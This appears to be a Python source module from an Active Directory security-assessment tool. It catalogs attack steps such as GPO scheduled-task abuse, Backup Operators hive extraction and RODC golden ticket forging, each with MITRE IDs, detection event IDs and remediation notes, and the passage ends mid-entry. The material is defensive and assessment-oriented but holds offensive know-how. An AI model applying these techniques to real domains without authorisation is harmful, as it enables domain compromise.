"""Canonical attack-step catalog.

This module centralizes known attack-step relations and their metadata so the CLI,
graph services, and reporting layers can share one source of truth.

Scope:
- Execution support classification (supported, unsupported, policy_blocked, context)
- Human-readable relation notes for UX
- Optional CTEM vulnerability key mapping for exploitation-style relations
- Remediation complexity, effort, and full-mitigation flag per step
- MITRE ATT&CK technique mapping per step
- Windows Event IDs for SOC detection per step
- BloodHound CE native edge flag and Cypher type names

remediation_complexity values:
  low        – Single GPO/registry/ACL change, minimal testing required.
  medium     – Configuration change requiring planning and testing; possible service impact.
  high       – Significant infrastructure change or architectural limitation; operational risk.
  very_high  – Requires architecture overhaul, PKI rebuild, or has persistent attacker capability.

can_fully_mitigate:
  True   – The step can be fully eliminated from attack paths.
  False  – The step is architecturally inherent to Windows AD (e.g., unconstrained delegation
           on DCs); the risk can only be reduced, not eliminated.

bh_native / bh_cypher_names:
  bh_native=True means the edge exists natively in BloodHound CE's graph (added by its
  collectors). Such edges are NOT uploaded via OpenGraph — they are already present.
  bh_cypher_names lists the exact PascalCase Cypher relationship type(s) used in BH CE
  queries. Some catalog entries map to multiple BH CE variants (e.g. ADCSESC6a/6b).
  ADscan-custom relations (LocalAdminPassReuse, Timeroasting, DumpLSA, etc.) have
  bh_native=False and are NOT included in BH CE Cypher queries.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field, replace
from functools import lru_cache
from typing import Any, Iterable, Literal, Mapping

from adscan_core.adcs_relations import is_adcs_relation
from adscan_core.reporting.arrival_class import arrival_step_summary
from adscan_core.reporting.i18n import tr
from adscan_core.reporting.i18n.formatting import fill_slots, join_sentences
from adscan_core.reporting.i18n.languages import SOURCE_LANGUAGE
from adscan_core.reporting.runbook_model import substitute_powershell_value
import adscan_internal.services.attack_step_prose as _prose
from adscan_core.reporting.principal_display import (
    declares_node_identities as _declares_node_identities,
)
from adscan_core.reporting.remediation_tokens import (
    degrade_canonical_tokens,
    domain_to_dn,
    domain_to_netbios,
    names_finding_object,
)
from adscan_core.reporting.verification_model import (
    METHOD_ANY,
    commands_text,
    writer_pending,
    legacy_text_from_items,
    legacy_text_to_items,
    normalize_verification,
    render_verification,
)
from adscan_core.reporting.unauthenticated_reach import (
    REACHED_VIA_GUEST_SESSION,
    notes_are_unauthenticated_reachable,
    reached_via_from_notes,
)


SupportKind = Literal["supported", "unsupported", "policy_blocked", "context"]
ExecutionTargetAccessRequirement = Literal["none", "computer_reachable"]
# Orthogonal to SupportKind / CompromiseSemantics: does the step SUCCEED outright
# (deterministic — a write / ACL edit / delegation primitive) or only if a
# recovered secret cracks or a guess lands (probabilistic — Kerberoasting,
# AS-REP Roasting, password spraying)? Governs the collapsed-pivot execution UX:
# probabilistic → multi-select (try several candidates, one crack is enough);
# deterministic → single-select (one destructive change is enough).
ExecutionDeterminism = Literal["deterministic", "probabilistic"]
# Orthogonal to SupportKind: what makes this step a CLIENT FINDING when ADscan
# did not execute it. ``support_kind`` answers "can ADscan run this"; this
# answers "if it did not run, is there still an exposure in the client's
# directory to report". The two are routinely confused, and conflating them is
# what let a step ADscan simply cannot perform be billed as a critical finding.
#
# * ``observed_configuration`` (DEFAULT) — the edge exists because ADscan READ a
#   misconfiguration out of the directory (a permissive ACL, a vulnerable
#   certificate template, an unconstrained-delegation flag). The weakness is
#   real whether or not ADscan can exploit it, so a not-assessed execution
#   status never erases the finding. This is the safe default: a new relation
#   that forgets to declare the axis keeps its finding.
# * ``execution_outcome`` — the edge is an AVENUE ADscan hypothesised, not a
#   misconfiguration it observed; the only proof it leads anywhere is execution.
#   When every one of its edges is not-assessed there is nothing observed to
#   report, and recording an open finding would bill the client for a gap in
#   ADscan's coverage.
FindingBasis = Literal["observed_configuration", "execution_outcome"]
CompromiseSemantics = Literal[
    "direct_target_compromise",
    "access_capability_only",
    "context_only",
    "credential_access_only",
    "other",
]
CompromiseEffort = Literal[
    "none",
    "immediate",
    "low",
    "medium",
    "high",
    "other",
]
SourceContextRequirement = Literal[
    "user_credentials",  # DEFAULT — any authenticated principal (most edges)
    "none",  # No auth needed (coercion, ASREPRoasting, Timeroasting)
    "local_admin_session",  # Admin shell on host required (dump-type edges)
    "machine_credential",  # Machine account TGT/hash required (AllowedToDelegate, RBCD)
    "mssql_rce_session",  # OS-command RCE channel on the SQL host (XpCmdshell)
    # established. Required by the MSSQL SYSTEM-escalation
    # follow-ups (SeImpersonate / token-theft), which run
    # THROUGH that channel and are recorded only after it
    # (mssql.py:run_xpcmdshell_system_escalation_followup).
]

_COMPLEXITY_ORDER: dict[str, int] = {"low": 0, "medium": 1, "high": 2, "very_high": 3}


class _NoNativeEventTelemetry(tuple):  # type: ignore[type-arg]
    """An EMPTY tuple that declares "this technique logs no Windows event".

    Subclassing ``tuple`` and staying empty is deliberate, and it is what makes
    the sentinel safe to introduce into a field ~90 entries and four renderers
    already read: a consumer that knows nothing about it sees a falsy, empty
    tuple of event IDs and renders exactly what it rendered before, so no
    renderer can ever print a sentinel token into a client document. The
    consumers that DO care (the coverage matrix's SOC axis and the didactic
    card) recognise it by identity.
    """

    __slots__ = ()


#: Declares that a technique leaves NO Windows event of its own, as an explicit
#: statement rather than the absence of one.
#:
#: ``detection_event_ids = ()`` is UNDECLARED: nobody has filled it in yet, and
#: the coverage matrix prints "pendiente" for the SOC column. That is the right
#: answer for a gap, and the wrong answer for a technique whose whole point is
#: that it is invisible to the Windows audit log. Timeroasting is the clearest
#: case: the request is ordinary NTP traffic to the domain controller, so there
#: is no security event to point a SOC at, and saying so is more valuable to a
#: CISO than any event ID. Without this sentinel the two cases are the same
#: value and the honest answer cannot be published.
#:
#: AUTHORING RULE: use it ONLY where the technique really leaves no event of its
#: own. A weak or indirect event is declared as that event instead. Claiming a
#: blind spot where telemetry exists is the same falsehood class as a false
#: negative, and this is the one cell a SOC reader will check against their own
#: SIEM. Every sentinel technique must also carry its English detection note in
#: :data:`NO_NATIVE_EVENT_DETECTION_NOTES` and its Spanish matrix sentence in
#: ``safeguard_profile._NO_NATIVE_EVENT_SOC_ES``, both of which must say WHERE
#: the SOC is blind and what detection it would take instead. Locked by the
#: detection-telemetry gates in ``tests/unit/test_attack_step_catalog.py``.
NO_NATIVE_EVENT_TELEMETRY: tuple[str, ...] = _NoNativeEventTelemetry()


def declares_no_native_event_telemetry(value: object) -> bool:
    """True when ``value`` is the :data:`NO_NATIVE_EVENT_TELEMETRY` sentinel.

    Args:
        value: Either a catalog entry or a ``detection_event_ids`` value.

    Returns:
        Whether the no-native-event declaration was made. Identity-based, so a
        plain ``()`` (undeclared) is never mistaken for it.
    """
    ids = getattr(value, "detection_event_ids", value)
    return ids is NO_NATIVE_EVENT_TELEMETRY


#: English, learner-facing note for each technique declaring
#: :data:`NO_NATIVE_EVENT_TELEMETRY`: where the audit log is blind, and the
#: detection that does see the technique. Rendered by the didactic card's
#: "How it's detected" section, so it is authored in English like every other
#: catalog string; the Spanish coverage-matrix wording lives at the Spanish
#: boundary in ``safeguard_profile``.
NO_NATIVE_EVENT_DETECTION_NOTES: dict[str, str] = {
    "timeroasting": (
        "No native Windows event: the request is a legitimate MS-SNTP time "
        "request to the domain controller, which the security audit log does "
        "not record. Detection is network telemetry: the volume of MS-SNTP "
        "requests carrying machine-account identifiers arriving from one host."
    ),
    "ldapanonymousbind": (
        "No native Windows event: domain controllers do not audit LDAP binds, "
        "so an anonymous bind and its directory reads leave the security log "
        "untouched. Visibility comes from raising the LDAP interface "
        "diagnostic logging on the domain controller, which records unsigned "
        "and cleartext binds, or from network telemetry of port 389 binds "
        "carrying an empty distinguished name."
    ),
    "ms17-010": (
        "No native Windows event: the exploit is carried inside SMBv1 "
        "pre-authentication traffic, so neither a successful nor a failed "
        "attempt produces a security event, and a kernel crash is all the host "
        "may show. Detection is network inspection of the malformed SMBv1 "
        "transaction; the useful precursor signal is enabling SMBv1 access "
        "auditing on the server, which records legitimate SMBv1 use and so "
        "shows the exposure the exploit needs."
    ),
}


@dataclass(frozen=True, slots=True)
class AttackStepCatalogEntry:
    """Definition for one attack-step relation."""

    relation: str
    support_kind: SupportKind
    support_reason: str
    compromise_semantics: CompromiseSemantics
    compromise_effort: CompromiseEffort
    category: str
    description: str
    # A relation a DISCOVERY phase proves and records (a credential found in a
    # share file, in Group Policy, in a directory attribute), with no technique
    # of its own to run inside a route. The value names that phase in client
    # prose. Inside a route such a step is reused when it is already proven,
    # re-verified from the stored credential when it is not, and otherwise says
    # that the phase proved it, never "not implemented". Every producer that
    # can record a step as ``success`` must name a relation that is supported
    # or producer-proven
    # (``tests/unit/services/test_producer_relations_are_executable_or_producer_proven.py``).
    producer_proven: str = ""
    vuln_key: str | None = None
    remediation_complexity: str = "medium"  # low | medium | high | very_high
    # NOT the SSOT for remediation CONTENT. Remediation prose/options/commands are
    # authored ONCE, anchored to the FINDING (VULN_CATALOG, keyed by ``vuln_key``)
    # and read through ``resolve_technique_prose`` — the plan, the report and the
    # step-knowledge DEEP remediation all come from there. ``remediation_effort``
    # (terse line) and ``remediation_steps`` (templated per-edge bullets) are a
    # legacy terse layer kept only for the ranking / terse-view consumers
    # (``attack_surface_analysis``, ``technique_priority``, the web attack-paths
    # page). Do NOT treat them as the source of a client-facing fix, and do NOT
    # route the plan lever content to them. Retiring them into a finding-derived
    # view is the staged follow-up in
    # ``docs/superpowers/specs/2026-11-28-remediation-content-single-ssot.md``.
    # Doctrine: CLAUDE.md § "Remediation content is ONE SSOT".
    remediation_effort: str = ""
    can_fully_mitigate: bool = True
    mitre_technique_id: str | None = None  # e.g. "T1558.003"
    mitre_technique_name: str | None = (
        None  # e.g. "Steal or Forge Kerberos Tickets: Kerberoasting"
    )
    # Windows Event IDs a SOC can hunt this technique on. Feeds the coverage
    # matrix's SOC column and the didactic card's "How it's detected" section.
    #
    #   ``("4769", …)``                -> declared: these are the events.
    #   ``NO_NATIVE_EVENT_TELEMETRY``  -> declared: the technique leaves NO
    #                                     Windows event of its own, and the
    #                                     detection that does see it is named
    #                                     in NO_NATIVE_EVENT_DETECTION_NOTES.
    #   ``()``                         -> UNDECLARED. The coverage matrix prints
    #                                     "pendiente" and the generator refuses
    #                                     to publish without --allow-pending.
    #
    # The sentinel exists because ``()`` cannot express the honest answer: a
    # technique that is invisible to the audit log by design looks identical to
    # one nobody has filled in yet. See :data:`NO_NATIVE_EVENT_TELEMETRY` for
    # the authoring rule (never claim a blind spot where telemetry exists).
    detection_event_ids: tuple[str, ...] = ()
    bh_native: bool = False  # True = edge exists natively in BloodHound CE's graph
    bh_cypher_names: tuple[
        str, ...
    ] = ()  # Cypher relationship type(s) for BH CE queries
    is_acl_edge: bool = (
        False  # True = ACL/ACE-derived object-control or extended-right edge
    )
    execution_relation_alias: str | None = None  # canonical execution-family relation
    requires_execution_context: bool = False
    execution_target_access_requirement: ExecutionTargetAccessRequirement = "none"
    # Whether this step's success is crack/guess-gated (probabilistic) or
    # succeeds outright (deterministic). Default deterministic — the conservative
    # single-destructive-action choice; only crack/spray relations set this.
    execution_determinism: ExecutionDeterminism = "deterministic"
    # What makes this step a client finding when it was not executed. See
    # :data:`FindingBasis`. Consumed by the attack-graph → finding derivation.
    finding_basis: FindingBasis = "observed_configuration"
    # Whether this finding is TIER-GATED or a CONDITION (always-fire). See
    # the ACL/tier-jump finding-gate spec
    # (docs/superpowers/specs/2026-10-02-acl-tier-jump-finding-gate.md § 2-3).
    #   True  -> TIER-GATED: the finding fires only when the SOURCE PRINCIPAL
    #            escalates a boundary it should not (upward tier crossing or a
    #            forest-trust crossing). Routed through the SSOT gate predicate
    #            at the finding-materialization seam. DCSync, the generic control
    #            group, constrained delegation, RBCD, LAPS/gMSA read, ADCS ESCs.
    #   False -> CONDITION: always-fire on its state; severity still modulated by
    #            context. kerberoast/asreproast, SMBv1, CVEs, krbtgt age,
    #            shadow_credentials_present, unconstrained_delegation, coercion,
    #            trust config, the NTLM/Kerberos posture findings, etc.
    #   None  -> UNDECLARED. Only valid for an entry with NO vuln_key (not a
    #            finding). A structural test
    #            (tests/unit/test_catalog_source_tier_gated_total.py) FAILS CI if
    #            any vuln_key-bearing entry leaves this None, so the tier-gated vs
    #            condition decision is forced at authoring time with no silent
    #            default.
    source_tier_gated: bool | None = None
    # What this technique's execution WRITES into the client's environment, as
    # the tuple of ``EnvironmentChangeLedger`` change ``kind`` tokens its
    # execution path registers (keys of ``cleanup_taxonomy.KIND_DISPLAY``).
    #
    # This is the ONE safeguard axis that is NOT derivable from any other
    # module, so it is declared HERE, beside the technique, and every consumer
    # (the customer-facing coverage matrix, the reports, the web platform) reads
    # it from the catalog instead of keeping its own copy. The rollback
    # lifecycle, the directory-vs-endpoint scope and the client-facing label of
    # each change are all DERIVED from these kinds (see
    # ``services/safeguard_profile.py``) rather than re-declared, so a declared
    # attribute can never contradict what the guardrail and the change ledger
    # actually do.
    #
    #   ``()``   -> declares the technique modifies NOTHING (read-only).
    #   ``None`` -> UNDECLARED. The coverage matrix prints "pendiente" for the
    #               derived columns and the generator refuses to publish without
    #               ``--allow-pending``; a structural test fails CI when a NEW
    #               customer-facing technique leaves this None, so adding a
    #               technique without its impact data fails loudly instead of
    #               shipping a silent gap.
    #
    # Declared in ``_ENVIRONMENT_CHANGE_DECLARATIONS`` (with the
    # ``register_change`` call site that proves each kind) and applied below,
    # following the same overlay pattern as the narratives.
    environment_change_kinds: tuple[str, ...] | None = None
    # The access ON THE TARGET that makes the technique possible, for a step
    # whose ``source_context_requirement`` ("user_credentials") only says "an
    # authenticated account". The coverage matrix's minimum-privilege column
    # reads it, so an ACL edge says "an account that holds AddMember on the
    # target object" instead of "any authenticated account (no privileges)".
    #
    #   a right name (``"AddMember"``, ``"ManageCA"``)  -> that right on the target
    #   :data:`REQUIRED_RIGHT_OWNER`                    -> owner of the target
    #   :data:`REQUIRED_RIGHT_CA_HOST_ADMIN`            -> administrator on the CA host
    #   ``None``                                        -> no target right needed
    #
    # Declared in ``_REQUIRED_TARGET_RIGHTS`` and applied below as an overlay.
    required_target_right: str | None = None
    # BloodHound-style narrative templates with placeholders.
    # Placeholders resolved at render time by render_step_narrative():
    #   {source}      — display name of source principal
    #   {target}      — display name of target principal
    #   {source_type} — "user" | "computer" | "group" | "domain" | "service account"
    #   {target_type} — same, for the destination
    #   {template}    — ADCS template name (if applicable; "" otherwise)
    #   {relation}    — human-formatted relation label (e.g. "Kerberoasting")
    # Long form: used in attack-path narratives section of the report.
    narrative_template: str = ""
    # Short form: one-liner used in cards / chips / tooltips (web + PDF).
    short_narrative_template: str = ""
    # Manual command a learner can run BY HAND with the standard offensive tool
    # (nxc / certipy / impacket / bloodyAD / rubeus, whichever is canonical for
    # this technique) to reproduce this step without ADscan. Consumed ONLY by the
    # interactive didactic mode (``deep`` level) so a junior on an HTB box — or a
    # senior meeting an unfamiliar attack — learns the by-hand equivalent. Keep it
    # a real, copy-pasteable invocation with ``<placeholder>`` tokens for the
    # values ADscan resolves at runtime (target, user, DC IP, template). Empty
    # string = no manual equivalent authored yet (the didactic card omits the
    # section). See CLAUDE.md § "ADscan is also a LEARNING tool".
    manual_command: str = ""
    # Independent-verification commands so the CLIENT can confirm the finding by
    # hand (killing the false-positive objection). Unlike the vendor-neutral
    # remediation prose, this DEDICATED verification block MAY name STANDARD
    # verification tools — never competitors. Two perspectives:
    #   verify_windows — native Microsoft / PowerShell (certutil, Get-ADUser,
    #     Get-Acl, dsacls, Get-ADObject, Get-SmbServerConfiguration): the
    #     preferred, sysadmin-runnable check.
    #   verify_linux — the standard offensive tool from a Linux box (nxc /
    #     netexec, certipy, impacket, bloodyAD) OR a thehacker.recipes reference
    #     URL for the technique.
    # Both accept the same placeholder set as narrative_template. Empty = not yet
    # authored (the verification block is omitted). See CLAUDE.md
    # § "Baked technique narratives" for the scoped exception this field carves.
    verify_windows: str = ""
    verify_linux: str = ""
    # The STRUCTURED independent-verification block (``verify`` / ``exploit`` /
    # ``references``, see ``adscan_core.reporting.verification_model``), authored
    # on the ``_NARRATIVE_OVERLAYS`` entry under the ``verification`` key. When it
    # is authored it is the ONE source: ``verify_windows`` / ``verify_linux`` and
    # ``manual_command`` above are DERIVED from it at import time, so the legacy
    # readers keep working and no content exists twice. ``None`` = not migrated
    # yet; the renderer then derives the structured block from the legacy free
    # strings (:func:`verification_template_for_entry`). Excluded from
    # comparison/hash because it is a dict.
    verification: Any = field(default=None, compare=False, hash=False, repr=False)
    # Structured remediation steps (ordered). Each string may also contain
    # the same placeholder set as narrative_template.
    remediation_steps: tuple[str, ...] = ()
    # What credential/session context the *source* principal must have before
    # this edge can be traversed.  Used by the DFS to block semantically-wrong
    # chains (e.g. AdminTo → AllowedToDelegate).
    source_context_requirement: SourceContextRequirement = "user_credentials"
    # What credential/session context this edge PRODUCES for the next edge in the
    # path, overriding the default derived from ``compromise_semantics`` (see
    # :func:`provides_context_for_entry`).  Only set when the semantics-derived
    # context is too coarse — e.g. ``XpCmdshell`` produces an ``mssql_rce_session``
    # that the MSSQL SYSTEM-escalation follow-ups require, which the generic
    # ``direct_target_compromise`` → ``credential_recovered`` mapping cannot express.
    provides_context: str | None = None
    # ── Scan-policy declarations (docs/superpowers/specs/2026-11-04-scan-policy-
    # checks-by-family-design.md § 4-5). Declared in the overlay tables below
    # (``_FAMILY_DECLARATIONS`` / ``_LOCKOUT_DECLARATIONS`` /
    # ``_SERVICE_INTERFERENCE_DECLARATIONS``), applied after construction like
    # ``environment_change_kinds``. Every default is the UNDECLARED sentinel, never
    # a value that reads as safe: a structural test fails CI for an executable
    # technique left undeclared, and the scan-policy resolver keeps an undeclared
    # technique out of the ``safe_for_production`` built-in.
    #
    #   family               -> one of ``adscan_core.scan_policy.families.FAMILY_IDS``;
    #                           ``None`` is REQUIRED for ``context`` relations (graph
    #                           glue, never a check) and forbidden otherwise.
    #   lockout_risk         -> ``not_applicable`` | ``none`` | ``bounded`` | ``possible``
    #                           | ``undeclared`` (see ``adscan_core.scan_policy.model``).
    #   lockout_guard        -> the named guard when ``lockout_risk == "bounded"``.
    #   service_interference -> ``none`` | ``transient`` | ``undeclared``.
    family: str | None = None
    lockout_risk: str = "undeclared"
    lockout_guard: str = ""
    service_interference: str = "undeclared"
    # The state this step leaves the object it reaches in, one of the closed
    # vocabulary ``adscan_core.reporting.object_state_track.RESULTING_STATES``
    # (``session_access``, ``sql_access``, ``os_execution_as_service``,
    # ``credentials_read``, ``acting_as_session_user``, ``system``). It is what
    # the report diagrams and the web graph read to draw an object's state
    # track: an access arrival lands on an access stage, an in-place step moves
    # the object to the stage of its state. ``None`` = the step moves no object
    # through a track: an ordinary control step, or a self-loop that is only a
    # PROPERTY of the object (an existing shadow credential, a delegation
    # setting), drawn as a mark on the object rather than a stage. Declared in
    # ``_RESULTING_STATE_DECLARATIONS`` and applied below as an overlay.
    resulting_state: str | None = None


def _entry(
    relation: str,
    *,
    support_kind: SupportKind,
    support_reason: str,
    compromise_semantics: CompromiseSemantics = "other",
    compromise_effort: CompromiseEffort = "other",
    category: str,
    description: str,
    producer_proven: str = "",
    vuln_key: str | None = None,
    remediation_complexity: str = "medium",
    remediation_effort: str = "",
    can_fully_mitigate: bool = True,
    mitre_technique_id: str | None = None,
    mitre_technique_name: str | None = None,
    detection_event_ids: tuple[str, ...] = (),
    bh_native: bool = False,
    bh_cypher_names: tuple[str, ...] = (),
    is_acl_edge: bool = False,
    execution_relation_alias: str | None = None,
    requires_execution_context: bool = False,
    execution_target_access_requirement: ExecutionTargetAccessRequirement = "none",
    execution_determinism: ExecutionDeterminism = "deterministic",
    finding_basis: FindingBasis = "observed_configuration",
    source_tier_gated: bool | None = None,
    narrative_template: str = "",
    short_narrative_template: str = "",
    manual_command: str = "",
    verify_windows: str = "",
    verify_linux: str = "",
    remediation_steps: tuple[str, ...] = (),
    source_context_requirement: SourceContextRequirement = "user_credentials",
    provides_context: str | None = None,
) -> AttackStepCatalogEntry:
    """Build a normalized catalog entry."""
    return AttackStepCatalogEntry(
        relation=str(relation or "").strip().lower(),
        support_kind=support_kind,
        support_reason=support_reason,
        compromise_semantics=compromise_semantics,
        compromise_effort=compromise_effort,
        category=category,
        description=description,
        producer_proven=str(producer_proven or "").strip(),
        vuln_key=vuln_key,
        remediation_complexity=remediation_complexity,
        remediation_effort=remediation_effort,
        can_fully_mitigate=can_fully_mitigate,
        mitre_technique_id=mitre_technique_id,
        mitre_technique_name=mitre_technique_name,
        detection_event_ids=detection_event_ids,
        bh_native=bh_native,
        bh_cypher_names=bh_cypher_names,
        is_acl_edge=is_acl_edge,
        execution_relation_alias=(
            str(execution_relation_alias or "").strip().lower() or None
        ),
        requires_execution_context=requires_execution_context,
        execution_target_access_requirement=execution_target_access_requirement,
        execution_determinism=execution_determinism,
        finding_basis=finding_basis,
        source_tier_gated=source_tier_gated,
        narrative_template=narrative_template.strip(),
        short_narrative_template=short_narrative_template.strip(),
        manual_command=manual_command.strip(),
        verify_windows=verify_windows.strip(),
        verify_linux=verify_linux.strip(),
        remediation_steps=tuple(remediation_steps),
        source_context_requirement=source_context_requirement,
        provides_context=provides_context,
    )


_CATALOG_ENTRIES: tuple[AttackStepCatalogEntry, ...] = (
    # ── Context / expansion ─────────────────────────────────────────────────
    _entry(
        "memberof",
        support_kind="context",
        support_reason="Context only (membership expansion); not executed",
        compromise_semantics="context_only",
        compromise_effort="none",
        category="context",
        description="Group membership pivot used for path expansion",
        remediation_complexity="low",
        remediation_effort="Remove the user/group from the over-privileged group.",
        can_fully_mitigate=True,
        # No MITRE — pure graph context node, not an attack technique
        bh_native=True,
        bh_cypher_names=("MemberOf",),
    ),
    _entry(
        # A GPO linked to a domain, site or OU applies to the objects under it.
        # The hop is structural (the engine traverses it like MemberOf): the
        # executable step is the control over the GPO that precedes it, so it
        # is context, never an unimplemented technique.
        "gplink",
        support_kind="context",
        support_reason="Context only (Group Policy link expansion); not executed",
        compromise_semantics="context_only",
        compromise_effort="none",
        category="context",
        description="Group Policy link: the GPO applies to the objects under the linked container",
        remediation_complexity="medium",
        remediation_effort=(
            "Unlink the GPO from the container, or remove the write rights on the GPO "
            "from principals outside the policy administrators."
        ),
        can_fully_mitigate=True,
        bh_native=True,
        bh_cypher_names=("GPLink",),
    ),
    _entry(
        # The reach edge a writable GPO carries to each computer it applies to.
        # The executable step: plant an item-targeted Immediate Scheduled Task
        # on the GPO (scoped to one computer) whose payload creates a local
        # administrator ADscan knows the secret of, wait for that computer's next
        # policy refresh, and confirm the account by authenticating to the host
        # as it. Confirmed, this is local-administrator access on the computer.
        "gpoimmediatetask",
        support_kind="supported",
        support_reason=(
            "Plant an item-targeted Immediate Scheduled Task on the writable GPO, "
            "scoped to one computer, and confirm the local administrator it creates"
        ),
        compromise_semantics="access_capability_only",
        compromise_effort="medium",
        category="lateral_movement",
        description=(
            "Local administrator access on a computer a writable Group Policy "
            "object applies to"
        ),
        remediation_complexity="medium",
        remediation_effort=(
            "Remove write rights on the Group Policy object from principals outside "
            "the policy administrators, or unlink it from the container so it no "
            "longer applies to the computer."
        ),
        can_fully_mitigate=True,
        mitre_technique_id="T1484.001",
        mitre_technique_name="Domain or Tenant Policy Modification: Group Policy Modification",
        # SYSVOL file write + gpt.ini/LDAP versionNumber bump (5136/5145), then
        # the task runs as SYSTEM at the target's next gpupdate (4698/4702),
        # creating and group-adding the local account (4720/4732).
        detection_event_ids=("5136", "5145", "4698", "4702", "4720", "4732"),
        bh_cypher_names=("GPOImmediateTask",),
        execution_target_access_requirement="computer_reachable",
    ),
    _entry(
        "privilegedgroupcontrol",
        support_kind="unsupported",
        support_reason="Membership-derived direct control outcome; no separate execution step",
        compromise_semantics="direct_target_compromise",
        compromise_effort="immediate",
        category="privilege",
        description="Direct control achieved through membership in a terminal privileged group",
        remediation_complexity="low",
        remediation_effort="Remove the principal from the privileged control group.",
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        # Same telemetry as AddMember / AddSelf, because the control IS the
        # membership: 4728 / 4732 / 4756 record the addition to a global, local
        # or universal group, and 4672 fires when the member next logs on and
        # the privileged rights that group confers are assigned to the session.
        detection_event_ids=("4728", "4732", "4756", "4672"),
    ),
    _entry(
        "backupoperatorescalation",
        support_kind="supported",
        support_reason=(
            "Backup Operators rights are used to read the SAM, SECURITY, and SYSTEM "
            "registry hives over the network and recover the domain controller's "
            "machine account hash."
        ),
        compromise_semantics="direct_target_compromise",
        compromise_effort="medium",
        category="privilege",
        description="Domain compromise via Backup Operators: remote registry hive extraction → DC machine account hash",
        remediation_complexity="medium",
        remediation_effort="Remove unnecessary membership from Backup Operators and constrain backup privileges.",
        can_fully_mitigate=True,
        mitre_technique_id="T1003.002",
        mitre_technique_name="OS Credential Dumping: Security Account Manager",
        detection_event_ids=("4656", "4663", "4624"),
    ),
    _entry(
        "printoperatorabuse",
        support_kind="unsupported",
        support_reason="Print Operators follow-up is modeled but not executed automatically yet",
        compromise_semantics="access_capability_only",
        compromise_effort="medium",
        category="privilege",
        description="Potential escalation path unlocked by Print Operators membership",
        remediation_complexity="medium",
        remediation_effort="Remove unnecessary membership from Print Operators and restrict DC local execution paths.",
        can_fully_mitigate=True,
        mitre_technique_id="T1547.006",
        mitre_technique_name="Boot or Logon Autostart Execution: Kernel Modules and Extensions",
        # The abuse route is the print spooler's driver installation, so it
        # surfaces on the same event as PrintNightmare: PrintService/Admin 316
        # (printer driver installed). 4672 fires on the Print Operator's logon,
        # when the driver-load right that makes the abuse possible is assigned
        # to the session.
        detection_event_ids=("316", "4672"),
    ),
    _entry(
        "dnsadminabuse",
        support_kind="policy_blocked",
        support_reason="DNSAdmins abuse is intentionally blocked in production-safe execution mode",
        compromise_semantics="direct_target_compromise",
        compromise_effort="medium",
        category="privilege",
        description="Potential domain compromise path via DNSAdmins abuse",
        remediation_complexity="medium",
        remediation_effort="Remove unnecessary DNSAdmins membership and harden DNS administration workflows.",
        can_fully_mitigate=True,
        mitre_technique_id="T1543.003",
        mitre_technique_name="Create or Modify System Process: Windows Service",
        # ServerLevelPluginDll abuse points the DNS service at an attacker DLL.
        # Only ids Microsoft documents are declared:
        # * 150 (Microsoft-Windows-DNS-Server-Service, DNS_EVENT_PLUGIN_INIT_FAILED,
        #   "could not load or initialize the plug-in DLL"): a DLL without the
        #   plug-in exports fails here, so it flags the attempt, not a load.
        #   https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc735829(v=ws.10)
        # * 4657 (registry value modified, with a SACL on the DNS Parameters
        #   key): the write to ServerLevelPluginDll itself.
        # 770 and 771 were dropped (2026-11-17): only third-party rules name
        # them, and no Microsoft page states what they record.
        detection_event_ids=("150", "4657"),
    ),
    _entry(
        "preparerodccredentialcaching",
        support_kind="supported",
        support_reason="RODC PRP preparation is supported through the dedicated RODC follow-up workflow",
        compromise_semantics="access_capability_only",
        compromise_effort="high",
        category="privilege",
        description="Prepare RODC credential caching by modifying the RODC password-replication policy",
        remediation_complexity="high",
        remediation_effort="Remove unnecessary RODC PRP delegation and review all principals allowed to modify RODC password-replication policy.",
        can_fully_mitigate=True,
        mitre_technique_id="T1098",
        mitre_technique_name="Account Manipulation",
        # Identical telemetry to ManageRodcPrp, which is the same write seen
        # from the ACL side: 5136 records the directory modification of
        # msDS-RevealOnDemandGroup on the RODC computer object and 4662 the
        # access to it.
        detection_event_ids=("5136", "4662"),
    ),
    _entry(
        "extractrodckrbtgtsecret",
        support_kind="supported",
        support_reason="RODC per-krbtgt extraction is supported through the dedicated follow-up workflow",
        compromise_semantics="credential_access_only",
        compromise_effort="high",
        category="credential_access",
        description="Extract the per-RODC krbtgt secret from the compromised RODC",
        remediation_complexity="high",
        remediation_effort="Prevent unauthorized RODC host access and monitor RODC memory/LSA extraction activity closely.",
        can_fully_mitigate=False,
        mitre_technique_id="T1003",
        mitre_technique_name="OS Credential Dumping",
        # Same shape as BackupOperatorEscalation, the catalog's other
        # registry/LSA secret extraction over the network: 4624 for the logon
        # to the RODC, 4656 / 4663 for the handle to and read of the secret,
        # plus 5145 for the administrative-share access that stages the
        # extractor (the technique declares a file_uploaded change).
        detection_event_ids=("4624", "4656", "4663", "5145"),
    ),
    _entry(
        "forgerodcgoldenticket",
        support_kind="supported",
        support_reason="RODC golden ticket forging is supported once per-RODC krbtgt material exists",
        compromise_semantics="credential_access_only",
        compromise_effort="high",
        category="kerberos",
        description="Forge a reusable RODC golden ticket from recovered per-RODC krbtgt material",
        remediation_complexity="high",
        remediation_effort="Rotate affected per-RODC krbtgt material and investigate unauthorized Kerberos ticket creation.",
        can_fully_mitigate=False,
        mitre_technique_id="T1558.001",
        mitre_technique_name="Steal or Forge Kerberos Tickets: Golden Ticket",
        # The forging itself is offline and logs nothing, so the detectable
        # moment is the forged ticket's USE, exactly as for RaiseChild: a 4769
        # service-ticket request with no preceding 4768, since no AS exchange
        # ever happened for that principal.
        detection_event_ids=("4769", "4768"),
    ),
    _entry(
        "kerberoskeylist",
        support_kind="supported",
        support_reason="Kerberos Key List is supported when AES material is available for the per-RODC krbtgt account",
        compromise_semantics="direct_target_compromise",
        compromise_effort="high",
        category="kerberos",
        description="Use the forged RODC golden ticket to request Key List data from a writable domain controller",
        remediation_complexity="high",
        remediation_effort="Review and reset replicated target credentials, rotate per-RODC krbtgt material, and investigate Key List abuse activity.",
        can_fully_mitigate=False,
        mitre_technique_id="T1558",
        mitre_technique_name="Steal or Forge Kerberos Tickets",
        # The Key List request rides a normal TGS exchange against the writable
        # domain controller, so the DC logs it as 4769, the same event
        # Kerberoasting is hunted on.
        detection_event_ids=("4769",),
    ),
    _entry(
        "localadminpassreuse",
        support_kind="context",
        support_reason="Observed local admin password reuse pivot; no direct execution step",
        compromise_semantics="context_only",
        compromise_effort="none",
